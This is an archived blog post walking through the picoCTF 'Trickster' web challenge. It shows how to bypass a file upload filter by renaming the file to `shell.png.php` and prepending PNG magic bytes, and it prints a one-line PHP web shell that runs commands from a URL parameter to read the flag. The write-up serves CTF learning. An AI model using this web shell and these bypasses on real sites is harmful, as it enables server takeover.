# CTF Day(21)

- **Source URL:** https://medium.com/@ahmednarmer1/ctf-day-21-1609f905029b?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250905212246/https://medium.com/@ahmednarmer1/ctf-day-21-1609f905029b
- **Fetched:** 2026-12-21
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9995 (id 9995)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# CTF Day(21)

## picoCTF Web Exploitation: Trickster

## Introduction

### File Upload Mechanism

File uploads are a common feature in web applications, allowing users to submit documents, images, or other data. However, **improper handling** of file uploads can lead to critical vulnerabilities, including **Remote Code Execution (RCE)** .

## Exploiting File Uploads in 3 Steps

To exploit a vulnerable file upload mechanism, all you need are 3 steps:

### 1- Identify the Attack Vector

Look for a **file upload function** in the web application. This is your entry point

### 2- Prepare Your Malicious Payload

Craft a **malicious file** (RCE payload) tailored to the backend language (like PHP, Python, or JSP).

If the application applies filters, try to **bypass them** using techniques such as:

- Double extensions (`shell.php.jpg`)
- Magic byte(**a specific sequence of bytes** at the **beginning of a file** that identifies the file’s **type**, **regardless of the extension**.) tricks
- MIME type spoofing

### 3-Trigger and Access the Payload

Once uploaded, try to **access the file directly** (e.g., `/uploads/shell.php`) and **trigger its execution**.

## Challenge Walkthrough

By reading the lab description, we saved time and quickly understood the main goal: **locate the file upload function**, **bypass any filters**, and **upload a file containing an RCE payload** that allows us to read the `flag` file from the server.

Upon accessing the lab, we’re presented with a simple interface containing two buttons:

1. **Browse…** — to select a file from the local machine.
2. **Upload File** — to send the selected file to the server.

When trying to upload a file with an extension other than `.png` the server responded with:

*Error: File name does not contain ‘.png’*


After inspecting the page resources, we found only basic **HTML** with nothing noteworthy. However, when we navigated to **/robots.txt**

- `/instructions.txt`
- `/uploads/`

Visiting the `/instructions.txt` file revealed several important hints about how the file upload system works:

1. **“Look for** **.png**
 **extension in the submitted files"**
→ This suggests that the application only checks if`.png` appears in the file name. So, naming our payload something like `shell.png.php` could **bypass the extension filter**.
2. **“Make sure the magic bytes match”**
→ This indicates a**magic byte check** is in place. To pass this, we can **manipulate the beginning of our malicious file** to mimic a real PNG header (e.g., start the file with `\x89PNG\r\n\x1a\n`), allowing it to pass validation while still containing executable code.
3. **“Store the uploaded files so that the admin can retrieve them later and do the necessary processing.”**
→ This implies the files are stored and accessible after upload. We can likely**visit the** **/uploads/**
 **directory** to locate and execute our payload.

So our solution to bypass filters will be :

**1-Extension Filter**

We bypass it by naming our file:

`shell.png.php`

This satisfies the `.png` check (since `.png` appears in the name), while the server still treats it as a **PHP file** and executes it.

**2-Magic Bytes Check**

We bypass this by modifying the file content to **start with valid PNG magic bytes**, either manually or using a tool like **Burp Suite**.

Add the PNG signature at the top of the file:

- `\x89PNG\r\n\x1a\n` note (in text mode `\x89`and \r\n\x1a\n Hidden Not printable) so dont be confused when you see only PNG in tools like burp suite
- Then append your PHP code below it.

`<?php system($_GET['cmd']); ?>````
/
<?php?> =>This is a PHP opening and closing tag.
system() => function in PHP is used to execute a system command
(like one you'd run in the terminal or command prompt) on the server.
$_GET[] =>superglobal variable that stores data from the URL's query string.
$_GET['cmd'] => take the value of the 'cmd' parameter from the URL.
/
```
Now visit /uploads/shell.png.php endpoint and try to execute command like whoami

After successfully uploading the PHP file with RCE functionality, the final step is to **execute a command that reads the flag file**.

First, we needed to locate the flag file. We started by listing the contents of the current directory, but nothing appeared. So, we moved one level up in the directory structure and explored again. This time, we found several files, and one of them stood out — a text file named **HFQWKODGMIYTO.txt**. Based on its unusual name and `.txt` extension, it was likely to be the flag file.

All we need now is a command to read **HFQWKODGMIYTO.txt**

and it will be cat ../HFQWKODGMIYTO.txt

## The Point of This Lab

This challenge is a simple yet important step toward understanding how to **bypass file upload restrictions**, specifically those based on **file extensions** and **magic byte validation**.
